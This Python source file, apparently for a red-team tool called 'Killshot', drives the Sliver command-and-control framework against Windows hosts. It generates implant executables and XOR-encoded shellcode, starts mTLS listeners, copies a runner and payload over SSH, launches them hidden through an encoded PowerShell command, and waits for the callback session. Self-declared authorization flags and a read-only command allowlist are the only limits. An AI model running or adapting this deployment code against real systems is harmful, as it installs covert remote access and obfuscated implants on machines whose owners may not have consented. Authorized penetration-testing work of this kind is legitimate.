#!/usr/bin/env python3
"""Authorized-lab orchestration for Killshot.

This module deliberately manages deployment credentials by reference. Passwords
are accepted only through an interactive prompt and remain in memory for the
duration of one operation; they are never written to profiles or reports.
"""

from __future__ import annotations

import argparse
import base64
import dataclasses
import getpass
import hashlib
import json
import os
from pathlib import Path
import re
import secrets
import shlex
import shutil
import subprocess
import sys
import tempfile
import time
from typing import Callable

from cryptography.fernet import Fernet, InvalidToken

from sliver_controller import ControllerError, request as controller_request, start_background


SCHEMA_VERSION = 1
DEFAULT_STATE_DIR = Path(os.environ.get("XDG_STATE_HOME", Path.home() / ".local/state")) / "killshot"
DEFAULT_CONFIG_DIR = Path(os.environ.get("XDG_CONFIG_HOME", Path.home() / ".config")) / "killshot"


class OpsError(RuntimeError):
    pass


@dataclasses.dataclass
class TargetProfile:
    name: str
    host: str
    username: str
    credential: str = ""
    authorized: bool = False
    ssh_port: int = 22
    auth: str = "key"  # key or prompt
    identity: str = ""
    platform: str = "windows"
    arch: str = "amd64"
    listener_port: int = 443
    callback: str = "127.0.0.1"
    remote_dir: str = r"C:\ProgramData\Killshot"
    remote_runner: str = r"C:\ProgramData\Killshot\runner.exe"
    server_tmux: str = "killshot-sliver"  # legacy profile field; no longer used
    server_binary: str = str(Path.home() / ".local/bin/sliver-server-master")

    def validate(self) -> None:
        if not self.name or any(c not in "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789-_" for c in self.name):
            raise OpsError("profile name may contain only letters, digits, '-' and '_'")
        if not self.host or not self.username:
            raise OpsError("host and username are required")
        if self.auth not in {"key", "prompt"}:
            raise OpsError("auth must be 'key' or 'prompt'")
        if self.auth == "key" and not self.identity:
            raise OpsError("key authentication requires an identity path")
        for value, label in ((self.ssh_port, "SSH port"), (self.listener_port, "listener port")):
            if not 1 <= int(value) <= 65535:
                raise OpsError(f"invalid {label}: {value}")


class ProfileStore:
    def __init__(self, config_dir: Path = DEFAULT_CONFIG_DIR):
        self.config_dir = Path(config_dir)
        self.path = self.config_dir / "profiles.json"

    def load_all(self) -> dict[str, TargetProfile]:
        if not self.path.exists():
            return {}
        raw = json.loads(self.path.read_text(encoding="utf-8"))
        if raw.get("schema") != SCHEMA_VERSION:
            raise OpsError(f"unsupported profile schema in {self.path}")
        profiles = {}
        for item in raw.get("profiles", []):
            profile = TargetProfile(**item)
            profile.validate()
            profiles[profile.name] = profile
        return profiles

    def save(self, profile: TargetProfile) -> None:
        profile.validate()
        profiles = self.load_all()
        profiles[profile.name] = profile
        self.config_dir.mkdir(parents=True, exist_ok=True, mode=0o700)
        payload = {
            "schema": SCHEMA_VERSION,
            "profiles": [dataclasses.asdict(profiles[name]) for name in sorted(profiles)],
        }
        _atomic_json(self.path, payload, 0o600)

    def delete(self, name: str) -> bool:
        profiles = self.load_all()
        if name not in profiles:
            return False
        del profiles[name]
        payload = {
            "schema": SCHEMA_VERSION,
            "profiles": [dataclasses.asdict(profiles[key]) for key in sorted(profiles)],
        }
        _atomic_json(self.path, payload, 0o600)
        return True


@dataclasses.dataclass
class CredentialProfile:
    name: str
    username: str
    auth: str = "password"  # password or key
    identity: str = ""

    def validate(self) -> None:
        if not self.name or any(c not in "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789-_" for c in self.name):
            raise OpsError("credential name may contain only letters, digits, '-' and '_'")
        if not self.username:
            raise OpsError("credential username is required")
        if self.auth not in {"password", "key"}:
            raise OpsError("credential auth must be password or key")
        if self.auth == "key" and not self.identity:
            raise OpsError("key credentials require an identity path")


class CredentialStore:
    """Encrypted local credential vault; hashes are deliberately unsupported."""

    def __init__(self, config_dir: Path = DEFAULT_CONFIG_DIR):
        self.config_dir = Path(config_dir)
        self.path = self.config_dir / "credentials.json"
        self.key_path = self.config_dir / "vault.key"

    def _fernet(self) -> Fernet:
        self.config_dir.mkdir(parents=True, exist_ok=True, mode=0o700)
        if not self.key_path.exists():
            fd = os.open(self.key_path, os.O_CREAT | os.O_EXCL | os.O_WRONLY, 0o600)
            with os.fdopen(fd, "wb") as stream:
                stream.write(Fernet.generate_key())
        self.key_path.chmod(0o600)
        return Fernet(self.key_path.read_bytes().strip())

    def load_all(self) -> dict[str, CredentialProfile]:
        if not self.path.exists():
            return {}
        raw = json.loads(self.path.read_text(encoding="utf-8"))
        result = {}
        for item in raw.get("credentials", []):
            profile = CredentialProfile(name=item["name"], username=item["username"],
                                        auth=item.get("auth", "password"), identity=item.get("identity", ""))
            profile.validate()
            result[profile.name] = profile
        return result

    def save(self, profile: CredentialProfile, password: str = "") -> None:
        profile.validate()
        raw = {"schema": SCHEMA_VERSION, "credentials": []}
        if self.path.exists():
            raw = json.loads(self.path.read_text(encoding="utf-8"))
        existing = {item["name"]: item for item in raw.get("credentials", [])}
        item = dataclasses.asdict(profile)
        if profile.auth == "password":
            if not password and profile.name not in existing:
                raise OpsError("password credentials require a password")
            if password:
                item["secret"] = self._fernet().encrypt(password.encode()).decode()
            else:
                item["secret"] = existing[profile.name].get("secret", "")
        existing[profile.name] = item
        _atomic_json(self.path, {"schema": SCHEMA_VERSION,
                                "credentials": [existing[key] for key in sorted(existing)]}, 0o600)

    def resolve(self, name: str) -> tuple[CredentialProfile, str | None]:
        profiles = self.load_all()
        if name not in profiles:
            raise OpsError(f"credential profile '{name}' does not exist")
        profile = profiles[name]
        if profile.auth == "key":
            return profile, None
        raw = json.loads(self.path.read_text(encoding="utf-8"))
        item = next(item for item in raw["credentials"] if item["name"] == name)
        try:
            return profile, self._fernet().decrypt(item["secret"].encode()).decode()
        except (InvalidToken, KeyError) as exc:
            raise OpsError(f"credential vault entry '{name}' cannot be decrypted") from exc

    def delete(self, name: str) -> bool:
        if not self.path.exists():
            return False
        raw = json.loads(self.path.read_text(encoding="utf-8"))
        items = [item for item in raw.get("credentials", []) if item["name"] != name]
        if len(items) == len(raw.get("credentials", [])):
            return False
        _atomic_json(self.path, {"schema": SCHEMA_VERSION, "credentials": items}, 0o600)
        return True


def _atomic_json(path: Path, value: object, mode: int = 0o600) -> None:
    path.parent.mkdir(parents=True, exist_ok=True, mode=0o700)
    fd, temp_name = tempfile.mkstemp(prefix=f".{path.name}.", dir=path.parent)
    try:
        os.fchmod(fd, mode)
        with os.fdopen(fd, "w", encoding="utf-8") as stream:
            json.dump(value, stream, indent=2, sort_keys=True)
            stream.write("\n")
        os.replace(temp_name, path)
    finally:
        try:
            os.unlink(temp_name)
        except FileNotFoundError:
            pass


def sha256_file(path: Path) -> str:
    digest = hashlib.sha256()
    with path.open("rb") as stream:
        for block in iter(lambda: stream.read(1024 * 1024), b""):
            digest.update(block)
    return digest.hexdigest()


class CommandRunner:
    def run(self, argv: list[str], *, timeout: int = 30, password: str | None = None) -> subprocess.CompletedProcess:
        pass_fds: tuple[int, ...] = ()
        read_fd = write_fd = None
        command = list(argv)
        if password is not None:
            if not shutil.which("sshpass"):
                raise OpsError("password authentication requires sshpass")
            read_fd, write_fd = os.pipe()
            os.write(write_fd, password.encode() + b"\n")
            os.close(write_fd)
            write_fd = None
            command = ["sshpass", "-d", str(read_fd), *command]
            pass_fds = (read_fd,)
        try:
            return subprocess.run(command, capture_output=True, text=True, timeout=timeout, pass_fds=pass_fds)
        finally:
            if read_fd is not None:
                os.close(read_fd)
            if write_fd is not None:
                os.close(write_fd)


class SliverOrchestrator:
    def __init__(self, profile: TargetProfile, *, state_dir: Path = DEFAULT_STATE_DIR,
                 runner: CommandRunner | None = None, password: str | None = None):
        profile.validate()
        if not profile.authorized:
            raise OpsError("profile is not marked authorized; update it only after verifying scope")
        self.profile = profile
        self.root = Path(state_dir) / "engagements" / profile.name
        self.payload_dir = self.root / "payloads"
        self.runner = runner or CommandRunner()
        self.password = password
        self.credential_store = CredentialStore()

    def _delivery_credential(self) -> tuple[str, str, str, str | None]:
        if self.profile.credential:
            credential, stored_password = self.credential_store.resolve(self.profile.credential)
            auth = "key" if credential.auth == "key" else "prompt"
            return credential.username, auth, credential.identity, self.password or stored_password
        return self.profile.username, self.profile.auth, self.profile.identity, self.password

    @property
    def controller_socket(self) -> Path:
        return self.root / "sliver.sock"

    def _controller_status(self) -> dict[str, object] | None:
        try:
            return controller_request(self.controller_socket, {"action": "status"}, 2)
        except (OSError, ControllerError, json.JSONDecodeError):
            return None

    def _controller_start(self) -> dict[str, object]:
        self.root.mkdir(parents=True, exist_ok=True, mode=0o700)
        server = Path(os.path.expanduser(self.profile.server_binary))
        if not server.is_file():
            raise OpsError(f"Sliver server binary not found: {server}")
        try:
            result = start_background(self.controller_socket, str(server), self.root / "sliver-console.log")
        except ControllerError as exc:
            raise OpsError(str(exc)) from exc
        self._record("server-ready", controller=str(self.controller_socket), pid=result.get("pid"))
        return result

    def _console(self, command: str, timeout: int = 90) -> str:
        client = shutil.which("sliver-client") or str(Path.home() / ".local/bin/sliver-client")
        if Path(client).is_file():
            def run_client() -> subprocess.CompletedProcess:
                with tempfile.NamedTemporaryFile("w", prefix="killshot-", suffix=".rc", encoding="utf-8") as rc:
                    rc.write(command + "\nexit\n")
                    rc.flush()
                    os.fchmod(rc.fileno(), 0o600)
                    return subprocess.run([client, "--rc", rc.name], capture_output=True, text=True,
                                          timeout=timeout)

            result = run_client()
            output = (result.stdout + result.stderr).lower()
            connection_failed = "connection to server failed" in output
            if connection_failed or (result.returncode and "connect" in output):
                self._controller_start()
                result = run_client()
            output = (result.stdout + result.stderr).strip()
            if result.returncode or "connection to server failed" in output.lower():
                raise OpsError(f"Sliver client command failed: {output}")
            return result.stdout.strip()
        controller = self._controller_status()
        if not controller or not controller.get("alive"):
            self._controller_start()
        try:
            return str(controller_request(self.controller_socket, {
                "action": "exec", "command": command, "timeout": timeout,
            }, timeout + 5).get("output", ""))
        except (OSError, ControllerError, json.JSONDecodeError) as exc:
            raise OpsError(f"Sliver controller command failed: {exc}") from exc

    def _record(self, event: str, **fields: object) -> None:
        self.root.mkdir(parents=True, exist_ok=True, mode=0o700)
        record = {"time": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()), "event": event, **fields}
        event_path = self.root / "events.jsonl"
        with event_path.open("a", encoding="utf-8") as stream:
            stream.write(json.dumps(record, sort_keys=True) + "\n")
        event_path.chmod(0o600)

    def _run_checked(self, argv: list[str], *, timeout: int = 30, password: str | None = None) -> str:
        result = self.runner.run(argv, timeout=timeout, password=password)
        if result.returncode:
            detail = (result.stderr or result.stdout).strip()
            raise OpsError(f"command failed ({shlex.join(argv)}): {detail}")
        return result.stdout

    def _ssh_base(self) -> list[str]:
        p = self.profile
        username, auth, identity, _ = self._delivery_credential()
        argv = ["ssh", "-p", str(p.ssh_port), "-o", "BatchMode=no", "-o", "StrictHostKeyChecking=accept-new"]
        if auth == "key":
            argv += ["-i", os.path.expanduser(identity), "-o", "BatchMode=yes"]
        return argv + [f"{username}@{p.host}"]

    def _scp_base(self) -> list[str]:
        p = self.profile
        _, auth, identity, _ = self._delivery_credential()
        argv = ["scp", "-P", str(p.ssh_port), "-o", "StrictHostKeyChecking=accept-new"]
        if auth == "key":
            argv += ["-i", os.path.expanduser(identity), "-o", "BatchMode=yes"]
        return argv

    def status(self) -> dict[str, object]:
        p = self.profile
        username, auth, _, password = self._delivery_credential()
        controller = self._controller_status()
        sockets = self.runner.run(["ss", "-lntp"])
        marker = f":{p.listener_port}"
        listener = sockets.returncode == 0 and marker in sockets.stdout and "sliver-server" in sockets.stdout
        ssh = self.runner.run([*self._ssh_base(), "cmd.exe", "/d", "/c", "echo", "KILLSHOT_OK"],
                              timeout=15, password=password if auth == "prompt" else None)
        result = {
            "profile": p.name,
            "authorized": p.authorized,
            "server_controller": bool(controller and controller.get("alive")),
            "listener": listener,
            "listener_port": p.listener_port,
            "target_reachable": ssh.returncode == 0 and "KILLSHOT_OK" in ssh.stdout,
        }
        self._record("status", **result)
        return result

    def ensure_listener(self, timeout: int = 15, *, verify_target: bool = True) -> None:
        if verify_target:
            status = self.status()
            listener_ready = bool(status["listener"])
            controller_ready = bool(status["server_controller"])
        else:
            controller = self._controller_status()
            sockets = self.runner.run(["ss", "-lntp"])
            listener_ready = (sockets.returncode == 0 and f":{self.profile.listener_port}" in sockets.stdout
                              and "sliver-server" in sockets.stdout)
            controller_ready = bool(controller and controller.get("alive"))
        if listener_ready:
            return
        if not controller_ready:
            # A separately managed Sliver server may already be reachable through
            # sliver-client even though Killshot has no local controller socket.
            try:
                self._console("jobs", timeout=15)
            except OpsError:
                self._controller_start()
                time.sleep(2)
            sockets = self.runner.run(["ss", "-lntp"])
            if f":{self.profile.listener_port}" in sockets.stdout and "sliver-server" in sockets.stdout:
                self._record("listener-restored", port=self.profile.listener_port)
                return
        self._console(f"mtls --lport {self.profile.listener_port}")
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            sockets = self.runner.run(["ss", "-lntp"])
            if f":{self.profile.listener_port}" in sockets.stdout and "sliver-server" in sockets.stdout:
                self._record("listener-ready", port=self.profile.listener_port)
                return
            time.sleep(0.5)
        raise OpsError(f"listener did not become ready on port {self.profile.listener_port}")

    def generate_executable(self, timeout: int = 300) -> tuple[Path, str, str, bool]:
        """Generate or reuse a standalone Sliver executable for protocol delivery."""
        self.ensure_listener(verify_target=False)
        p = self.profile
        material = {
            "server": self._server_fingerprint(), "platform": p.platform, "arch": p.arch,
            "callback": p.callback, "listener_port": p.listener_port, "format": "executable",
        }
        key = hashlib.sha256(json.dumps(material, sort_keys=True).encode()).hexdigest()[:24]
        self.payload_dir.mkdir(parents=True, exist_ok=True, mode=0o700)
        suffix = ".exe" if p.platform == "windows" else ""
        payload = self.payload_dir / f"{key}{suffix}"
        metadata = self.payload_dir / f"{key}.executable.json"
        if payload.is_file() and metadata.is_file():
            info = json.loads(metadata.read_text(encoding="utf-8"))
            digest = sha256_file(payload)
            if info.get("sha256") == digest:
                self._record("executable-reused", path=str(payload), sha256=digest,
                             session_name=info["session_name"])
                return payload, digest, info["session_name"], True
        session_name = f"killshot-{secrets.token_hex(6)}"
        command = (
            f"generate --mtls {p.callback}:{p.listener_port} --os {p.platform} --arch {p.arch} "
            f"--format executable --save {payload} --name {session_name} --skip-symbols"
        )
        self._console(command, timeout=timeout)
        if not payload.is_file():
            raise OpsError("Sliver executable generation did not produce an artifact")
        payload.chmod(0o700)
        digest = sha256_file(payload)
        _atomic_json(metadata, {
            "schema": SCHEMA_VERSION, "sha256": digest, "session_name": session_name,
            "created": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        })
        self._record("executable-generated", path=str(payload), sha256=digest,
                     session_name=session_name, platform=p.platform)
        return payload, digest, session_name, False

    def _server_fingerprint(self) -> str:
        from contextlib import closing
        import sqlite3

        path = Path(os.path.expanduser(self.profile.server_binary))
        binary_digest = sha256_file(path) if path.is_file() else "unknown"
        identity = Path(os.environ.get("SLIVER_CONFIG_DIR", Path.home() / ".sliver")) / "sliver.db"
        identity_digest = "unavailable"
        if identity.is_file():
            try:
                with closing(sqlite3.connect(f"file:{identity}?mode=ro", uri=True)) as database:
                    certificates = [
                        row[0]
                        for row in database.execute(
                            "SELECT certificate_pem FROM certificate_authorities "
                            "WHERE ca_type = 'mtls-server' ORDER BY certificate_pem"
                        )
                    ]
                if certificates:
                    identity_digest = hashlib.sha256(
                        "\n".join(certificates).encode("utf-8")
                    ).hexdigest()
            except sqlite3.Error:
                pass
        return f"{binary_digest}:{identity_digest}"

    def cache_key(self) -> str:
        p = self.profile
        material = {
            "server": self._server_fingerprint(), "platform": p.platform, "arch": p.arch,
            "callback": p.callback, "listener_port": p.listener_port, "format": "shellcode",
            "implant_type": "session", "shellcode_bypass": 1, "shellcode_exitopt": 3,
        }
        return hashlib.sha256(json.dumps(material, sort_keys=True).encode()).hexdigest()[:24]

    def _cached_payload(self) -> tuple[Path, str, str] | None:
        key = self.cache_key()
        metadata = self.payload_dir / f"{key}.json"
        encoded = self.payload_dir / f"{key}.enc"
        if not metadata.is_file() or not encoded.is_file():
            return None
        info = json.loads(metadata.read_text(encoding="utf-8"))
        if info.get("sha256") != sha256_file(encoded):
            return None
        return encoded, info["sha256"], info["session_name"]

    def session_present(self, session_name: str) -> bool:
        if not session_name:
            return False
        output = self._console("sessions")
        name_pattern = re.compile(
            rf"(?<![A-Za-z0-9_-]){re.escape(session_name)}(?![A-Za-z0-9_-])"
        )
        matching_rows = [line for line in output.splitlines() if name_pattern.search(line)]
        return any("[DEAD]" not in line.upper() for line in matching_rows)

    def generate_or_reuse(self, timeout: int = 240, *, force: bool = False) -> tuple[Path, str, str, bool]:
        self.ensure_listener(verify_target=False)
        cached = None if force else self._cached_payload()
        if cached:
            self._record("payload-reused", path=str(cached[0]), sha256=cached[1], session_name=cached[2])
            return *cached, True
        self.payload_dir.mkdir(parents=True, exist_ok=True, mode=0o700)
        key = self.cache_key()
        raw = self.payload_dir / f"{key}.bin"
        encoded = self.payload_dir / f"{key}.enc"
        session_name = f"killshot-{secrets.token_hex(6)}"
        command = (
            f"generate --mtls {self.profile.callback}:{self.profile.listener_port} "
            f"--os {self.profile.platform} --arch {self.profile.arch} --format shellcode "
            f"--save {raw} --name {session_name} --skip-symbols --shellcode-encoder none "
            "--shellcode-exitopt 3 --shellcode-bypass 1"
        )
        output = self._console(command, timeout=timeout)
        if not raw.is_file():
            detail = output[-2000:] if output else "no console output"
            raise OpsError(f"Sliver payload generation did not produce an artifact: {detail}")
        key_byte = secrets.randbelow(254) + 1
        source = raw.read_bytes()
        encoded.write_bytes(base64.b64encode(bytes([key_byte]) + bytes(b ^ key_byte for b in source)))
        encoded.chmod(0o600)
        raw.unlink()
        digest = sha256_file(encoded)
        _atomic_json(self.payload_dir / f"{key}.json", {
            "schema": SCHEMA_VERSION, "sha256": digest, "session_name": session_name,
            "cache_key": key, "created": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        })
        self._record("payload-generated", path=str(encoded), sha256=digest, session_name=session_name)
        return encoded, digest, session_name, False

    def deploy(self, local_runner: Path, *, wait: int = 90) -> dict[str, object]:
        local_runner = Path(local_runner)
        if not local_runner.is_file():
            raise OpsError(f"runner not found: {local_runner}")
        self.ensure_listener()
        payload, digest, session_name, reused = self.generate_or_reuse()
        p = self.profile
        if reused and self.session_present(session_name):
            result = {"profile": p.name, "session_name": session_name, "connected": True,
                      "already_connected": True, "payload_reused": True,
                      "payload_sha256": digest, "remote_pid": "existing"}
            self._record("deploy-reused-session", **result)
            return result
        username, auth, _, stored_password = self._delivery_credential()
        password = stored_password if auth == "prompt" else None
        mkdir = f'powershell -NoProfile -Command "New-Item -ItemType Directory -Force -Path \'{p.remote_dir}\' | Out-Null"'
        self._run_checked([*self._ssh_base(), mkdir], password=password)
        remote_payload = p.remote_dir.rstrip("\\") + "\\" + payload.name
        self._run_checked([*self._scp_base(), str(local_runner), f"{username}@{p.host}:{p.remote_runner}"],
                          timeout=120, password=password)
        self._run_checked([*self._scp_base(), str(payload), f"{username}@{p.host}:{remote_payload}"],
                          timeout=120, password=password)
        ps = (
            f"$p=Start-Process -FilePath '{p.remote_runner}' -ArgumentList @('-self','-local',"
            f"'{remote_payload}','-sha256','{digest}') -WindowStyle Hidden -PassThru; $p.Id"
        )
        encoded_ps = base64.b64encode(ps.encode("utf-16-le")).decode()
        output = self._run_checked([*self._ssh_base(), "powershell", "-NoProfile", "-EncodedCommand", encoded_ps],
                                   timeout=30, password=password)
        remote_pid = output.strip().splitlines()[-1] if output.strip() else "unknown"
        deadline = time.monotonic() + wait
        connected = False
        while time.monotonic() < deadline:
            if session_name in self._console("sessions"):
                connected = True
                break
            time.sleep(2)
        result = {"profile": p.name, "session_name": session_name, "connected": connected,
                  "already_connected": False,
                  "payload_reused": reused, "payload_sha256": digest, "remote_pid": remote_pid}
        self._record("deploy", **result)
        if not connected:
            raise OpsError(f"payload started as PID {remote_pid}, but session {session_name} was not observed")
        return result

    def run_read_only(self, session: str, command: str, *, timeout: int = 90) -> dict[str, object]:
        """Run one catalog-approved read-only Sliver command."""
        from killshot_modules import MODULES

        allowed = {
            action.command
            for module in MODULES if module.category == "read-only"
            for action in module.actions if action.executable and action.command
        }
        if command not in allowed:
            raise OpsError("module action is not approved for autonomous execution")
        if not session or any(c not in "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789-_" for c in session):
            raise OpsError("invalid session identifier")
        p = self.profile
        self._console(f"use {session}")
        output = self._console(command, timeout=timeout)
        result = {"profile": p.name, "session": session, "command": command, "output": output}
        self._record("module-read-only", profile=p.name, session=session, command=command)
        return result

    def run_console_command(self, command: str, *, timeout: int = 90) -> str:
        """Execute an approved interactive-console command through the controller."""
        command = command.strip()
        if not command or any(token in command for token in ("\n", "\r", ";", "&&", "||")):
            raise OpsError("invalid console command")
        verb = command.split()[0].lower()
        exact = {"sessions", "jobs", "ping", "whoami", "getuid", "pwd", "ls", "ps", "info", "help"}
        if verb not in exact and verb != "use" and not verb.startswith("sa-"):
            raise OpsError("command is not available in the integrated safe console")
        if verb == "use":
            parts = command.split()
            if len(parts) != 2 or any(c not in "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789-_" for c in parts[1]):
                raise OpsError("usage: use <session-id-or-name>")
        output = self._console(command, timeout=timeout)
        self._record("console-command", command=command)
        return output


def _get_profile(name: str, store: ProfileStore) -> TargetProfile:
    profiles = store.load_all()
    if name not in profiles:
        raise OpsError(f"unknown profile '{name}'")
    return profiles[name]


def _password_for(profile: TargetProfile) -> str | None:
    return getpass.getpass(f"SSH password for {profile.username}@{profile.host}: ") if profile.auth == "prompt" else None


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(description="Killshot authorized-lab orchestrator")
    sub = parser.add_subparsers(dest="command", required=True)
    add = sub.add_parser("profile-add", help="create or update an authorized target profile")
    add.add_argument("name"); add.add_argument("--host", required=True); add.add_argument("--username", required=True)
    add.add_argument("--ssh-port", type=int, default=22); add.add_argument("--auth", choices=("key", "prompt"), default="key")
    add.add_argument("--identity", default=""); add.add_argument("--listener-port", type=int, default=443)
    add.add_argument("--callback", default="127.0.0.1"); add.add_argument("--authorized", action="store_true")
    for name in ("status", "deploy", "module-run"):
        cmd = sub.add_parser(name)
        cmd.add_argument("profile")
        if name == "deploy":
            cmd.add_argument("--runner", required=True, type=Path)
            cmd.add_argument("--confirm", required=True, help="must exactly match the profile name")
        elif name == "module-run":
            cmd.add_argument("--session", required=True)
            cmd.add_argument("--module", required=True)
            cmd.add_argument("--action", required=True)
    sub.add_parser("profiles")
    sub.add_parser("tui")
    return parser


def main(argv: list[str] | None = None) -> int:
    args = build_parser().parse_args(argv)
    store = ProfileStore()
    try:
        if args.command == "profile-add":
            profile = TargetProfile(name=args.name, host=args.host, username=args.username,
                                    ssh_port=args.ssh_port, auth=args.auth, identity=args.identity,
                                    listener_port=args.listener_port, callback=args.callback,
                                    authorized=args.authorized)
            store.save(profile)
            print(json.dumps({"saved": profile.name, "authorized": profile.authorized}, indent=2))
            return 0
        if args.command == "profiles":
            print("\n".join(store.load_all()) or "No profiles configured")
            return 0
        if args.command == "tui":
            from killshot_tui import run_tui
            run_tui(store)
            return 0
        profile = _get_profile(args.profile, store)
        ops = SliverOrchestrator(profile, password=_password_for(profile))
        if args.command == "status":
            print(json.dumps(ops.status(), indent=2, sort_keys=True))
            return 0
        if args.command == "module-run":
            from killshot_modules import get_module
            module = get_module(args.module)
            action = next((item for item in module.actions if item.name == args.action), None)
            if action is None:
                raise OpsError("unknown module action")
            if not action.executable:
                raise OpsError(action.reason or "module action is disabled")
            result = ops.run_read_only(args.session, action.command)
            print(result["output"])
            return 0
        if args.confirm != profile.name:
            raise OpsError("--confirm must exactly match the authorized profile name")
        print(json.dumps(ops.deploy(args.runner), indent=2, sort_keys=True))
        return 0
    except (OpsError, OSError, json.JSONDecodeError) as exc:
        print(f"[!] {exc}", file=sys.stderr)
        return 1


if __name__ == "__main__":
    raise SystemExit(main())
